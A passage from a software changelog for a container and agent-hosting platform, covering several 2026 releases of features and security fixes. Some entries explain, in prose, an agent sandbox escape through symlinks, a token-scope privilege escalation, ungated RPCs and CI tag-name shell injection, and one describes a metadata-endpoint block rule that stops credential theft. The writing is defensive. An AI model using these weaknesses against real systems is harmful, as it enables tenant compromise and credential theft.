  `cloud.google.com/go/compute` (#1975), `mark3labs/mcp-go` (#1973),
  `controller-runtime` (#1972), `agent-sandbox` (#1974) and the
  `opentelemetry-operations-go` metric exporter (#1976).

## [0.83.0] - 2026-09-20

### Added

- **Agent tracker broker (epic #1920, Phase 0 and Phase 1): update a GitHub
  or GitLab issue from a box without the forge credential ever entering
  the box.** The credential is held in daemon custody (decision D1 in
  `docs/architecture/agent-tracker-broker.md`), opt-in per tenant, and
  the box only ever asks the platform to act. Design: (#1924).
  - `TrackerConnection` contract, store and gRPC service, with a
    `containarium tracker connect | list | status | disconnect` CLI
    (#1950, #1930, #1932). `connect` validates the credential through a
    new `DescribeCredential` on both the GitHub and GitLab adapters
    (#1931).
  - Read verbs: `GetTrackerIssue`, `ListTrackerIssues`,
    `GetTrackerChange` RPCs and CLI, on a provider-neutral `Provider`
    interface with a shared conformance suite run against both adapters
    (#1933, #1934).
  - Write verbs: `CommentOnTrackerIssue`, `ClaimTrackerIssue` and
    `SetTrackerIssueLabels` RPCs, each stamped with a platform-derived
    identity and with agent-supplied text sanitized before it reaches the
    forge (#1935, #1937, #1938, #1940, #1941, #1942).
  - A run is bound to its connection: `RunAgentSkill` mints a
    `tracker_conn` JWT claim, the `run_id` claim is propagated to gRPC
    handlers, and the broker enforces the run-to-connection binding, so a
    box can act only through the connection its run was started with
    (#1936, #1939, #1943, #1944, #1945).
  - `SECRET_DELIVERY_BROKER_ONLY`: a write-only secret delivery mode for
    credentials that must never be readable from inside a box (#1925,
    #1921).
  - Tracker tools in the platform MCP server (`tracker_*`), with client
    methods, gated by a new `CONTAINARIUM_MCP_TOOLS` allow-list so an
    operator chooses which tools an agent sees (#1946, #1947, #1948).
  - Phase 2 (#1923): **submit a change request without a push credential
    in the box.** `SubmitTrackerChange` bundles the run's committed
    workspace out of the box, pushes it from a fresh temporary bare
    repository on the host (no hooks, no inherited git config) to a
    branch the daemon chooses, opens the change request through the
    provider adapter, and writes an audit event. The request carries no
    remote and no target ref, so an agent cannot aim at a default or
    protected branch. Malformed or oversized bundles are rejected before
    any upstream call. Surfaces: `containarium tracker change submit
    <username> <connection> <issue>` (needs a run-scoped token whose run
    has a recorded `git_source`) and the `tracker_submit_change` platform
    MCP tool; host git is a preflight, and `tracker status` reports it
    (#1951, #1952, #1953, #1954, #1955, #1956, #1957, #1958).
- **Release builds ship a pre-built Caddy** instead of compiling it on
  every host during app-hosting setup (#1916).

### Fixed

- **`containarium collaborator` was registered twice** under the
  client/server split; the stale entry is removed from
  `movedServerCommands` (#1928).
- **The web UI collaborator dialog sent the deprecated scalar SSH key
  field**; it now sends `ssh_public_keys` (#1914).
- **Terraform: `boot_disk_auto_delete` can now be overridden** for the
  spot jump-server (#1915).

## [0.82.0] - 2026-09-18

### Added

- **A freeform-topology reference crew, `freeform-crew`, ships in the
  embedded crew catalog.** `RunCrew` and the `list_crews` MCP tool have
  always advertised `pipeline | orchestrator | freeform`, but no crew
  definition anywhere used `freeform`, so that code path had never been
  driven by a real crew. It reuses the same two neutral reference skills
  as `hello-crew` (`relay-agent` as the entry point, delegating to
  `hello-agent` within its existing `allowed_peers`). (#1898)
- **`RunCrewRequest` accepts a caller-supplied `run_id`**, resolved with
  the same validation `RunAgentSkill` already uses and before any
  catalog or topology lookup — a malformed id fails the RPC rather than
  a half-started run. It becomes `CrewRun.id`, so a caller that keeps its
  own run archive shares one identifier with the daemon's crew run and
  its audit trail. Empty keeps today's behaviour (a generated id).
  (#1899, #1900)
- **`containarium create --region`** — a placement hint for a control
  plane that fronts more than one region, in the same family as `--pool`
  and `--backend-id`, also exposed on the `create_container` MCP tool. A
  standalone or single-region daemon ignores it, and an unset region
  leaves the request body byte-identical to before. (#1907)
- **`containarium org get-default-region` / `org set-default-region` and
  a `containarium regions` command** — the CLI had no `org` command
  group at all, so an org with no default region had no CLI-reachable way
  to set one. `org` is scaffolded as a group so later org-level verbs are
  additive. (#1607, #1908)
- **`Collaborator.ssh_public_keys`** (repeated) on the collaborator
  response. The response side previously packed every authorized key
  into the single `ssh_public_key` scalar, newline-joined; that
  deprecated scalar now carries just the first key — a real single key,
  matching how the request side's deprecated scalar already behaves.
  (#1144, #1911)
- **`add_collaborator`, `list_collaborators` and `remove_collaborator`
  MCP tools** — thin wrappers over the same collaborator endpoints the
  CLI and web UI already call, scoped `containers:write` / `containers:read`
  like any other container operation. (#1912)
- **Optional GitHub-direct daemon self-upgrade by tag.**
  `TriggerUpgradeRequest.github_tag` (CLI: `containarium backends upgrade
  --github-tag <tag>`) makes the daemon download its release binary
  straight from GitHub Releases, verify it against `SHA256SUMS.txt`,
  smoke-test it and atomically swap it in behind the same watchdog the
  sentinel-served path uses. It has no sentinel dependency, so a daemon
  with no sentinel configured can still self-update. Opt-in: an empty
  `github_tag` leaves the existing upgrade path unchanged. (#1028, #1913)

### Fixed

- **`TriggerUpgrade` no longer rejects silently when the daemon has no
  auto-updater configured.** The request did reach the target daemon,
  which refused it without logging anything, so the failure looked like
  a routing problem upstream. The rejection is now logged and the error
  names the missing flag. (#1909)

## [0.81.2] - 2026-09-18

### Fixed

- **Fleet-wide `GetMetrics` and `ListContainers` no longer silently drop
  a backend's data when the sentinel marks its peer unhealthy for even
  one poll tick** — a transient health blip (a peer mid-restart, a
  tunnel reconnect) made every container on that backend render as
  blank stats or vanish from the fleet list entirely, indistinguishable
  from "this backend genuinely has none." Both responses now carry an
  `unreachable_backends` field (backend ID + reason) so callers can tell
  the two apart. (#1901, #1903, #1902, #1904)
- **Lifecycle operations on a container hosted on a currently-unreachable
  backend no longer report it as "not found."** `DeleteContainer`,
  `StartContainer`, `StopContainer`, `ResizeContainer`, `CleanupDisk`,
  single-container `GetMetrics`, the collaborator RPCs, `DebugContainer`,
  and `TriggerClamavScan` all shared the same underlying gap
  (`FindContainerPeer` returning a bare `nil` for "unhealthy peer" and
  "not on any peer" alike) — a real, existing container could be
  misreported as gone during a transient backend blip. (#1905, #1906)
- **`pool join` no longer warns about a missing sentinel auth secret
  when one is already durably provisioned** via an existing
  `EnvironmentFile=` drop-in, and no longer silently drops the
  reference to that file on a re-join without the flag/env var passed.
  (#1895)
- **Container create only waits for cloud-init when the base image
  actually ships it** — the default `images:ubuntu/24.04` base doesn't
  include cloud-init, so every create paid a fixed 5s dead wait for
  nothing. (#1896)

## [0.81.1] - 2026-09-17

> Supersedes the broken `v0.81.0` tag, which was cut without this
> CHANGELOG section or the `pkg/version/version.go` bump the release CI
> requires — its release build failed the `verify-release` gate before
> publishing anything. No artifacts were ever published from `v0.81.0`;
> this is the real 0.81 release.

### Added

- **App-hosting warns when a DNS-01 subject's zone isn't in the credential's
  scope**, instead of only discovering the mismatch when the ACME challenge
  itself fails. (#1891)

### Fixed

- **`egress-via-client` start/stop now requires tenant ownership** — the
  RPC accepted any caller's tenant ID without checking it against the
  caller's own tenant, letting one tenant start or stop another tenant's
  egress proxy. (#1890)
- **An invalid Kubernetes tenant name is now rejected early, with a clear
  error**, instead of failing opaquely deeper in the k8s backend. (#1889)
- **A tunnel token persist failure is now a hard error, not a warning** —
  silently continuing left the sentinel and the primary disagreeing about
  the token that had actually been persisted. (#1888)
- **Idle read deadlines now close vanished-peer sentinel connections**,
  instead of leaving them open indefinitely once the peer is gone. (#1887)
- **`SaveConnection` actually deduplicates by flow ID** — traffic-flow
  records were being double-recorded. (#1886)
- **A peer-forwarded `StartContainer` now stamps `LastStartedAt` too**,
  matching the locally-started path. (#1885)
- **ZAP/pentest `MarkResolved` now scopes to its own scan run**, instead of
  marking findings resolved fleet-wide. (#1884)
- **`DeleteVM` now retries through Incus's transient running-state race**
  instead of failing on a VM that is mid-transition. (#1883)
- **App TLS-subject reconciliation now checks live Caddy routes, not just
  `dbRoutes`**, closing a gap where a route removed outside the DB record
  kept its TLS subject around. (#1881)
- **VM primary-IP selection now excludes k3s's own `cni0`/flannel
  bridges**, which could otherwise be picked over the VM's real primary
  interface. (#1879)
- **The agent run lease now records the workspace before the git fetch
  attempt, not after** — a fetch failure previously left the lease with no
  workspace recorded at all. (#1875)

### Internal

- e2e: sweep leftover cluster instances pre-flight, not just on exit. (#1877)

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.80.1...v0.81.1

## [0.80.1] - 2026-09-16

### Fixed

- **A tunnel-promoted primary could register successfully in the sentinel's
  `PrimaryRegistry` and still 502 for a declared alias.** `--public-aliases`
  only tells the sentinel which SNI hostnames route to a primary's tunnel —
  it's still the primary's own Caddy that has to be configured to serve
  each one, and nothing verified that second half of the contract. A new
  end-to-end reachability probe (`checkTunnelPrimaries`) dials each
  tunnel-backed primary's Hostname/Aliases through the same path the SNI
  router uses, completes a real TLS+HTTP round trip, and treats a 502 as
  unreachable, recording per-hostname results (`AliasHealth`) visible via
  `GET /sentinel/primaries`. (#1872, #1873)

- **The "Managed clusters KVM e2e" lane failed 100% of the time since
  2026-09-13**, looping on Incus's `VM agent isn't currently running`
  during cluster provisioning. `IncusHost.WaitReady`'s documented contract
  says it waits for the guest agent as well as the network, but only ever
  waited for network — the QEMU guest agent connects over a separate vsock
  channel that can lag well behind it on a loaded host, and a failed
  provisioning attempt deleted and recreated the VM every reconcile tick,
  so the race never had a chance to resolve on its own. `WaitReady` now
  waits for both, sharing the caller's single timeout budget. (#1862,
  #1863)

- **`TestStatus_ReportsReadyWarmingAndMinWarm` was flaky (~50% failure
  rate)** because `warmOne` committed a warmed member's ready-ring append
  and its `warming--` decrement in two separate mutex sections, so a
  concurrent `Status()`/`ReadyCount()` read could transiently double-count
  a still-settling member. Both updates now commit under one lock
  acquisition. (#1856, #1857)

- **A failed audit-log write was logged and otherwise untracked.** All
  three async audit writers (HTTP middleware, gRPC interceptor, event
  subscriber) persist off the request path so a slow or unavailable
  audit store never adds latency to — or fails — the action being
  audited; but that meant a write failure (the store returning an
  error, or a full buffered channel dropping an entry before the store
  was even called) was previously visible only as a `log.Printf` line
  in the daemon's stdout. A row that was never written is otherwise
  undetectable — nothing else notices its absence. Both failure modes
  now increment a shared counter, reported via the new admin-gated `GET
  /v1/audit/health` (same auth gate as the existing `/v1/audit/logs`:
  admin role or `audit:read` scope).

- **agent-box's `AGENTBOX_ROOT` sandbox boundary was a lexical prefix
  check with no symlink resolution.** `validatePathCtx` compared
  `filepath.Abs` + `filepath.Clean` of the requested path against the
  sandbox root — neither touches the filesystem, so a symlink placed
  anywhere inside the root and pointing outside it passed the check even
  though the actual read/write/exec on that path follows the symlink at
  the OS level and escapes the sandbox. The boundary comparison now
  resolves symlinks on both sides (a new `resolveSymlinks` helper that
  tolerates a not-yet-existing leaf, so `write_file` creating a new file
  still works) before comparing. Applies to both the `AGENTBOX_ROOT`
  floor and the MCP client-advertised-roots fallback.

- **`AddRoute`/`UpdateRoute` could silently repoint a hostname another
  creator already owned.** `RouteStore.Save` was an unconditional upsert
  by `full_domain` with no comparison against the existing route's
  `created_by` — an admin (or an automated reconciliation path) naming a
  hostname that already routed to another tenant's container would
  silently steal that traffic. `Save` now refuses with
  `ErrRouteOwnershipConflict` (surfaced as gRPC `AlreadyExists`) when
  `full_domain` belongs to a different creator, inside the same
  transaction as the upsert so two concurrent Saves can't race past the
  check. Routes written before this existed (`created_by` empty) are
  exempt from the refusal so the upgrade can't lock anyone out, but the
  first post-upgrade touch backfills the owner so the hostname is
  protected from then on. `AddRoute`/`UpdateRoute` now also record the
  authenticated admin as `created_by`, which they previously left blank.

- **Refresh-token rotation could be exchanged more than once under a race,
  contradicting the documented single-use contract.** `RefreshToken`
  minted the new `(access, refresh)` pair before revoking the presented
  jti; two concurrent exchanges of the same refresh token could both pass
  validation and both walk away with a valid new pair. Revocation is now
  an atomic claim performed *before* minting — `RevokeClaim` reports
  whether a given call was the one that actually recorded the jti as
  spent, so only the caller that wins it may mint. Reuse of an
  already-rotated refresh token — whether from a losing concurrent racer
  or a genuine stolen-token replay, the two are indistinguishable from
  the server's side — now revokes the entire rotation family, so every
  token descended from that login stops working rather than leaving a
  narrower race window open.

### Added

- **`RunAgentSkill` accepts a git source/ref**, fetched into the run's
  workspace after seeding succeeds (so a fetch failure still has a
  fully-formed, end-able lease to clean up); reported back as
  `git_commit`/`workspace_path`. (#1859, #1864)
- **Per-run seed directory and workspace**, removed when the run's lease
  ends — replaces the single box-level seed path so a crew member or
  queue worker sharing a box with a one-off run no longer has its files
  deleted when that unrelated run's lease ends. (#1860, #1865)
- **Hook-mode + keep-N retention in the scheduled backup runner**
  (`scripts/backup-all-tenants.sh`): accepts `--hook <path>` tenant config
  lines alongside plain `pg_dump`, and switches retention from
  delete-then-create to `backup prune --keep N` run only after a
  successful create, so a failed backup can no longer leave a tenant with
  zero backups. `restore-tenant.sh` gains `--id` to target a specific
  backup once more than one exists. (#1839, #1853)
- **`GET /v1/audit/health`** reports `persistFailureCount` and
  `persistFailureSince` — see above.

## [0.79.2] - 2026-09-14

### Added

- **Real client IP behind a CDN: `--client-ip-header` + `--trusted-proxy-cidrs`**
  (#1829). When an app-hosting daemon sits behind a CDN that terminates the
  client connection (e.g. a Cloudflare-proxied hostname), the visitor's IP
  arrives in a header such as `CF-Connecting-IP`, not in the PROXY-protocol
  source — so every container saw the CDN edge IP. The daemon now emits Caddy's
  `client_ip_headers` and unions the CDN's published ranges into
  `trusted_proxies`, so the header is honored only from the CDN's own networks.
  The PROXY-protocol allow list is deliberately **not** widened (a CDN never
  sends PROXY headers; widening would let an edge forge a source). The
  configuration is remembered and re-applied by the stub-revert self-heal
  (same path as #400), closing the durability gap where a daemon or Caddy
  restart silently dropped a hand-patched config. Independent of
  `--proxy-protocol`; wildcards and malformed CIDRs are refused at startup.
  See `docs/PROXY-PROTOCOL.md` → "CDN-fronted hosts".

- **Backup retention/pruning** (#1839). `containarium backup prune <user>
  [--database db] --keep N` deletes older backup records, keeping only
  the newest N per (username, database) — or per (username, label) for a
  `--hook` backup, since a hook backup's label fills the same slot. Omit
  `--database` to prune every database the tenant has backups for, each
  independently. One record's delete failure (e.g. a transient
  object-store error) never aborts pruning the rest. This was the
  missing half of a scheduled backup (#1831, #1836): a schedule that
  only ever creates and never prunes fills its backup directory or GCS
  bucket without bound. Lands as `PruneBackups` on `BackupService`
  (proto-first, REST via grpc-gateway); deliberately not exposed as an
  MCP tool, same as `backup delete`.

## [0.79.1] - 2026-09-14

### Added

- **Tenant self-registered backup recipient** (#1836). A tenant can
  `secrets set <user> CONTAINARIUM_BACKUP_AGE_RECIPIENT age1...` once and
  every later `backup create` with no `--age-recipient` flag encrypts to
  it automatically — the missing piece for a *scheduled* backup, which
  has no operator present to pass the flag on each run. An explicit
  `--age-recipient` on a call still overrides the registered one; neither
  a tenant with nothing registered nor a standalone daemon (no secrets
  store) is an error — both mean plaintext, unchanged from before. The
  value rides the existing tenant-scoped Secrets API (versioned, audited,
  eligible for the tenant's own KMS-backed KEK) rather than a new config
  mechanism; the matching private identity is never registered this way
  and never touches the platform.

## [0.79.0] - 2026-09-13

Credential-less, tenant-encrypted database backups for multi-tenant fleets.

### Added

- **Credential-less backup hook + user-held dump encryption** (#1831).
  `containarium backup create` gains two composable, opt-in options for
  multi-tenant deployments. `--hook <abs-path>` runs the tenant's own
  program inside the container and captures its stdout as the dump, so no
  DB credential ever crosses to the platform (and databases nested inside
  an in-container Docker stack become backup-able). `--age-recipient age1…`
  encrypts the dump in-process to a user-held age key before it is staged
  or uploaded, so the daemon's disk, the object store and the operator only
  ever hold ciphertext; the SHA-256 integrity gate covers the stored
  ciphertext and is checked before decryption. `backup restore` on an
  encrypted record requires `--age-identity-file` (per-call, never stored).
  Hook dumps are opaque and are stored/listed/fetched but not auto-restored.
  Plaintext `pg_dump` backups are byte-for-byte unchanged. New dependency:
  `filippo.io/age` (pure Go). See `docs/DB-BACKUP-OPERATIONS.md`.

## [0.78.1] - 2026-09-13

Execution-scoped authorization: a skill run's credentials now die with the
run. Supersedes burned v0.78.0 — that tag's `release.yml` build failed its
own version/changelog check (this entry and the version-constant bump are
the fix); its other three publish workflows had already gone out under
`v0.78.0` by the time the check caught it, so that tag stays and this one
carries the release. Design: `docs/architecture/execution-scoped-authorization.md`
and PRD: `docs/product/execution-scoped-authorization.md`, both in
FootprintAI/Containarium-cloud.

### Added

- **`RunAgentSkill` holds a credential lease for every run and ends it on
  exit.** Both the delegated platform JWT and the model-gateway token
  minted for a skill run are revoked and wiped from the box the moment the
  run returns — on success, on an agent error, and on a cancelled caller
  alike — instead of living out their full 30-minute TTL after the run has
  already finished. (#1826)
- `RunAgentSkillRequest`/`Response` and `StartAgentWorkerResponse` carry a
  `run_id` — caller-supplied or generated — bound into both credential
  types' claims, so a leaked or misused token can be traced back to the
  run that minted it. (#1824, #1826)
- `internal/runlease`: the reusable primitive behind the lease — revoke
  every credential, then wipe the seed files, with per-step timeouts and a
  measured worst case. (#1823)
- `containarium audit query --run-id <id>` finds a run's
  `agent.run_lease_issue` / `agent.run_lease_end` audit rows. (#1825)
- `model-gateway`: an in-memory revocation store and an opt-in
  `POST /__gateway/revoke` admin endpoint, so the gateway can run and
  revoke tokens standalone, without the daemon's Postgres-backed store.
  Published as its own image, `ghcr.io/footprintai/containarium-model-gateway`.
  (#1827)
- `scripts/agent-skill-lease-e2e.sh`, wired into `cluster-e2e.yml`: proves
  in CI that a run's gateway token is refused within milliseconds of the
  run returning (measured 9–18ms against a 5000ms budget), and fails red
  if a run's credentials are ever left unrevoked or revoked too late.
  (#1828)

## [0.77.0] - 2026-09-13

### Added

- **BYOC host security posture, now loud at enrollment time** (#1103,
  #1808). `cloud enroll` and `pool join` print the same advisory "Host
  security posture" section `containarium doctor` already renders (disk
  encryption, Secure Boot, sshd hardening, auditd, unattended upgrades,
  metadata reachability, tunnel-token exposure), at the moment a host
  actually joins — previously only discoverable later via a separate
  `doctor` run or the cloud webui's per-host badges. Published
  `docs/security/BYOC-HOST-HARDENING-BASELINE.md` as the customer-facing
  form of the check table; advisory only, does not block enrollment.
- **Metadata-endpoint block, unconditional, for every enrolled/joined
  host** (#1103, #1810, #1811). `cloud enroll` and `pool join` now
  insert an idempotent `iptables` FORWARD rule blocking the container
  bridge's traffic to the cloud metadata endpoint (`169.254.169.254`) —
  closing the pivot from a compromised tenant workload to instance
  credentials — and install a systemd unit so the rule survives a
  reboot. Deliberately narrower than the full eBPF network-policy engine
  (no capacity/incident risk on small hosts); scoped to forwarded
  container-bridge traffic only, so host-level cloud tooling (guest
  agent, `gcloud`, disk-resize scripts) is unaffected. **No opt-out** —
  this is the control that stops a tenant pod from reaching the host's
  cloud identity, so neither command lets it be consciously disabled. A
  genuine environment failure (missing `iptables`, bridge not yet
  created, nftables-only host) is still only a printed warning, never a
  blocked enroll/join. A hidden `containarium hostharden block-metadata
  <bridge>` subcommand exists for manual re-application.

### Fixed

- **Release build's `buf` install broke on any upstream `buf` release
  requiring a newer Go than this repo pins** — `go install
  .../buf@latest` failed with `buf@v1.73.0 requires go >= 1.26.7
  (running go 1.26.6)`, caught rehearsing this very release. Replaced
  with a pinned, checksum-verified `buf` release binary download in
  `release.yml`, which has no dependency on the runner's Go toolchain.

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.76.2...v0.77.0

## [0.76.2] - 2026-09-11

### Fixed

- **`POST /v1/backends/upgrade` (`TriggerUpgrade`) 404'd over HTTP/REST on
  every version that has shipped it** (#1805) — `containarium backends
  upgrade --http` and the MCP `upgrade_backend` tool were both broken, with
  no working fallback (the CLI's upgrade subcommand hardcodes an HTTP URL
  regardless of `--server` scheme, so there was no gRPC escape hatch
  either). `http.ServeMux`'s longest-prefix-wins rule routed the request
  into the legacy `/v1/backends/` subtree handler (kept around for the
  per-backend `/system-info` forward), which 404s anything it doesn't
  recognize, instead of the exact-path grpc-gateway route the RPC needed —
  a gap left over from when `/v1/backends` was promoted to proto-first
  (#354) without accounting for later sub-routes. Registered as its own
  exact path now, same pattern as the existing `ListBackends` entry.

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.76.1...v0.76.2

## [0.76.1] - 2026-09-10

### Added

- **VM serial console access for BYOC hosts** (#1753, #1755, #1757, #1764).
  Incus's console ring-buffer log is now exposed via `GetConsoleLog`, plus a
  live interactive attach to a VM instance's serial console. A
  console-multiplex agent on VirtualBox-hosted BYOC hosts and a sentinel
  console router make the console reachable from outside the host's own
  network, matching the reachability box owners already have for LXC
  containers.
- **DNS-01 provider credential verification** (#1740). Beyond checking a
  credential is present and propagated, the daemon now authenticates it
  against the provider's own API before relying on it for issuance.
- **CLI split into `containarium` (client) and `containariumd` (server)**
  (#1788-#1795, #1797, #1798, #1800). Server-only code is now build-tag
  isolated from the client binary, enforced by new CI gates (dependency
  graph, command-tree allow-list, parity between the two tag sets). The
  release workflow now publishes `containariumd-*` and continues to mirror
  `containarium-*` for compatibility; startup/deploy/install scripts and
  collaborator commands were flipped to the split binaries.

### Fixed

- **`su`-based shell diagnostics reported a bare permission error instead of
  naming the missing account** (#1487, #1768, #1771). The debug path now
  distinguishes a missing host account from a missing in-container account
  and names which one is absent.
- **DNS-01 provider credentials never reached Caddy's own process
  environment on some ordering** (#1738), addressed alongside the
  verification work above.
- **New secrets could still land as `env` delivery in one path** (#1741);
  default is now `file` delivery.
- **CPU admission check-then-act race** (#1742) closed in the server's
  admission path.
- **Caddy's HTTP server could reclaim `:443` from an active L4
  SNI-passthrough server** (#1744) under a second ordering not covered by
  the v0.75.0 fix.
- **`namespace.yaml`** in the Helm chart is now guarded on
  `gateway.enabled` (#1746), avoiding a namespace resource when the
  gateway is disabled.
- **`ListContainers` bypassed the `box.BoxBackend` seam** (#1747), now
  dispatched through it like the rest of the container RPCs.
- **Hypervisor agent's handshake reader could silently swallow console
  input** (#1758) on the new VM console path.
- **`/terminal` WebSocket route on the gateway had no tenant check**
  (#1765), allowing a request to reach a terminal session it shouldn't.
- **`traffic_aggregates` rows were never cleaned up** (#1770); cleanup now
  removes stale rows alongside the raw flow data it already pruned.

### Documentation

- Console access design for BYOC VM hosts (#1748).
- README shows the `--http --server` form of ssh-config sync (#1767).
- Architecture design for splitting the CLI into `containarium` (client)
  and `containariumd` (server) (#1769).
- Operator docs and runbooks updated to reference `containariumd` for
  on-host commands (#1799).

### Internal

- Dependency bumps: `sigs.k8s.io/controller-runtime` 0.24.1→0.25.0,
  `github.com/mark3labs/mcp-go` 0.58.0→1.0.0, `google.golang.org/api`
  0.294.0→0.297.0, `sigs.k8s.io/agent-sandbox` 1.0.0→1.0.1 (#1759, #1760,
  #1762, #1763).

**Note:** `v0.76.0` was tagged without the required version-bump commit and
its release-notes build failed before publishing a GitHub Release. Its
build/image/PyPI workflows had already fired and published under that
version number by the time the mistake was caught (PyPI does not allow
re-uploading a burned version — see `docs/RELEASE-PROCESS.md`). The tag is
left in git history as dead, matching the `v0.48.0` precedent; this
release supersedes it and is otherwise identical in scope.

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.75.0...v0.76.1

## [0.75.0] - 2026-09-06

### Added

- **gRPC audit interceptor** (#1605). `audit_logs` was fed by exactly one
  writer — the HTTP/grpc-gateway middleware — so an RPC served on the native
  gRPC port produced no audit row while the identical RPC served over REST
  produced one. A new interceptor covers the native gRPC server too, deduped
  against grpc-gateway's in-process forwarding so a REST call still produces
  exactly one row.
- **DNS-01 provider credential verification** (#1739). Beyond checking a
  credential is present and propagated, the daemon now authenticates it
  against the provider's own API (Cloudflare's `/user/tokens/verify` today) —
  a credential can be present, non-empty, and still revoked or wrong.

### Fixed

- **Sentinel admin sshd host key regenerated on every restart** (#1596),
  degrading `StrictHostKeyChecking` from a real MITM signal into routine
  noise and breaking non-interactive tooling. The key is now generated once
  and persisted, the same pattern already used for sshpiper's own host key.
- **`ensureDNSIssuers` replaced a policy's whole issuer array** instead of
  repairing it in place (#1671), silently discarding `external_account`
  (EAB), `trusted_roots_pem_files`, and any hand-set issuer config the
  moment DNS-01 needed adding. Now repairs each ACME issuer in place; a
  non-ACME issuer (e.g. `internal`) is left untouched entirely.
- **DNS-01 provider credentials never reached Caddy's own process
  environment** (#1597). Caddy runs in its own container; the daemon built
  it with the right module and emitted the right `{env.CF_API_TOKEN}`
  placeholder, but nothing ever set that variable where Caddy could see
  it — regardless of whether it was correctly configured on the daemon's
  side. The credential is now propagated into Caddy's systemd environment,
  with a clear error when it resolves empty.
- **Secrets defaulted to `env` delivery** (#1604) — readable by any
  same-container process via `/proc/<pid>/environ`, and printed in
  cleartext by `incus config show` regardless of at-rest encryption. New
  secrets now default to `file` delivery (tmpfs, absent from the Incus
  config entirely); `env` remains fully supported via `--delivery env`, and
  existing secrets keep whatever mode they were written with.
- **CPU admission check-then-act race** (#1588). Two concurrent
  creates/resizes against the same host could each admit against a stale
  committed-cores snapshot and jointly exceed the overcommit ceiling. An
  admitted request now reserves its cores for the duration of the caller's
  mutation, closing the race across create, resize, and cluster-node
  provisioning.
- **Caddy's HTTP server could reclaim `:443` from an active L4
  SNI-passthrough server** (#1743), producing two servers bound to the same
  port and ~50% intermittent TLS handshake failures on passthrough
  hostnames — silent at the application level and easy to mistake for
  client/network flakiness. The HTTP server's listen list now checks L4's
  live state and excludes `:443` while L4 owns it.

### Internal

- CI now runs a regression test for the Makefile variable-injection class
  of bug the v0.74.0 release fixed (#1732).

**Full diff**: https://github.com/FootprintAI/Containarium/compare/v0.74.0...v0.75.0

## [0.74.0] - 2026-09-05

Six of the seven changes here are security fixes. The three ungated-RPC
findings were reachable on every release up to and including v0.73.0.

### Security

- **ComposeAutostartService let any caller act on ANY tenant's box** (#1716).
  All four handlers took `_ context.Context` — the tell that they could not
  have checked anything — then passed the caller-supplied `username` straight
  to a command exec'd inside that tenant's box. Any caller reaching the gRPC
  surface could name any tenant and enable or disable compose autostart in
  their box, or read what stacks they run.

  Reads now take `containers:read`, mutations take `containers:write`, and all
  four check `AuthorizeTenant` against the username. `Disable` is the direction
  worth naming: removing autostart from someone else's stack is silent until
  their services fail to come back after a reboot.

- **The fleet-wide threat blocklist could be mutated by anyone** (#1717).
  `AddBadDestination`/`RemoveBadDestination` had no guard at all. They now
  require `security:write` **and** the admin role — this is platform config,
  not tenant data. Adding a bad CIDR is a nuisance somebody notices; removing
  one quietly disables a detection rule and nothing looks wrong afterwards.

- **Nine read-only RPCs returned platform config with no guard** (#1718).
  Each now takes the read scope its own file already uses. Most are close to
  public already, but the ones that matter disclosed which security tooling is
  enabled and configured: whether pentesting and ZAP run and with which
  scanners, whether the eBPF sentry is up and if not why, whether an alerting
  webhook secret exists, and what the blocklist watches for.

- **An empty scopes claim read as UNRESTRICTED** (#1722). A carried-but-empty
  metadata value returned `(nil, false)`, and nil means "no restriction" — so
  "this credential holds nothing" and "this credential is unrestricted" gave
  the same answer, the permissive one. The context-value path never had the
  bug, so the two transports disagreed about identical input.

  Not reachable in production: every writer guards on `len(scopes) > 0` and
  the mint omits the claim entirely for zero scopes. The real harm was in
  tests — an assertion written as "a caller with no scopes is denied" passed
  whether or not the guard under test existed.

- **Two script-injection surfaces in the release workflow** (#1602). `Create
  release notes` and `Assemble bundle tarball` interpolated
  `${{ github.ref_name }}` directly into `run:` blocks. Git permits shell
  metacharacters in tag names, and Actions splices the value in textually
  before the shell parses it. Both now route it through `env:`.

### Added

- **Every registered RPC is asserted to carry an auth guard** (#1685). An AST
  scan over the registered services fails the build when a handler has no
  `auth.Require*`/`AuthorizeTenant` call and no documented exemption. This is
  the systematic half of the three findings above: without it, a forgotten
  guard is *ungated*, not denied, and nothing says so.

- **The audit hash chain's root is anchored outside the database** (#1706).
  Until now a privileged rewrite of the audit log was undetectable, because
  the only copy of the chain's root lived in the same database as the rows it
  attests to.

### Docs

- Vulnerability reports route to `security@containarium.dev`, and the policy
  now states explicitly that it binds maintainers and internal audits too —
  this repository is public, so an issue describing an unguarded code path is
  a disclosure regardless of who opened it.

## [0.73.0] - 2026-09-04

### Security

- **An exchange granting nothing minted an UNRESTRICTED token** (#1713).
  `ExchangeDelegatedToken` computed the scope intersection correctly, reported
  it honestly, and then handed back a token that ignored it.

  The trap is the claim shape. `HasScope` treats an **absent** scopes claim as
  "no restriction", and the generator omits the claim entirely when handed zero
  scopes. So an empty grant does not mint a powerless token — it mints an
  unlimited one. A caller holding only `tokens:delegate` could request
  `secrets:read`, be correctly granted nothing, and receive a token that passes
  `RequireScope` for every scope in the system.

  That is the escalation #1676 closed, reopened by the endpoint added in
  v0.72.0 to close it on the cloud path. An exchange that would grant nothing
  is now refused rather than minted: there is no way to express "no authority"
  in this claim, and a token genuinely carrying zero scopes could not be used
  for anything anyway.

  Reaching it required holding `tokens:delegate`, which is granted deliberately
  and in practice only to the cloud control plane — which does not call the
  endpoint yet. The window was one release.

  The test that should have caught it asserted on the response's
  `granted_scopes` field, which was correct and said `[]`. The assertion was on
  the report rather than the credential. It is replaced by tests that inspect
  the minted token.

### Added

- **Delegated tokens carry roles, intersected with the caller's** (#1714).
  A delegated token was minted with no roles at all, so it failed every one of
  the 111 handlers gated on `RequireRole(admin)` and every cross-tenant
  `AuthorizeTenant` path. The scope half worked; without roles the token could
  not do the job the endpoint exists for.

  Roles now follow the same rule as scopes — intersected with the caller's,
  never unioned — with one deliberate difference. An absent **scopes** claim
  reads as unrestricted, which is why an empty scope grant is refused. An
  absent **roles** claim reads as no roles at all, so empty is already the safe
  state; the only way to get roles wrong would be to inherit admin silently.
  An empty roles request therefore grants none, and a caller that needs a role
  names it.

  `IntersectRoles` is deliberately not `IntersectScopes` with different
  arguments: that function treats a nil caller as "no ceiling", which is right
  for scopes and would let a caller holding **no roles** mint an admin token.
  The two agree on every case where the caller holds something, so only a
  role-less caller distinguishes them — and there is a test for exactly that.

  `containarium token delegate` gains `--roles`.

## [0.72.0] - 2026-09-04

### Added

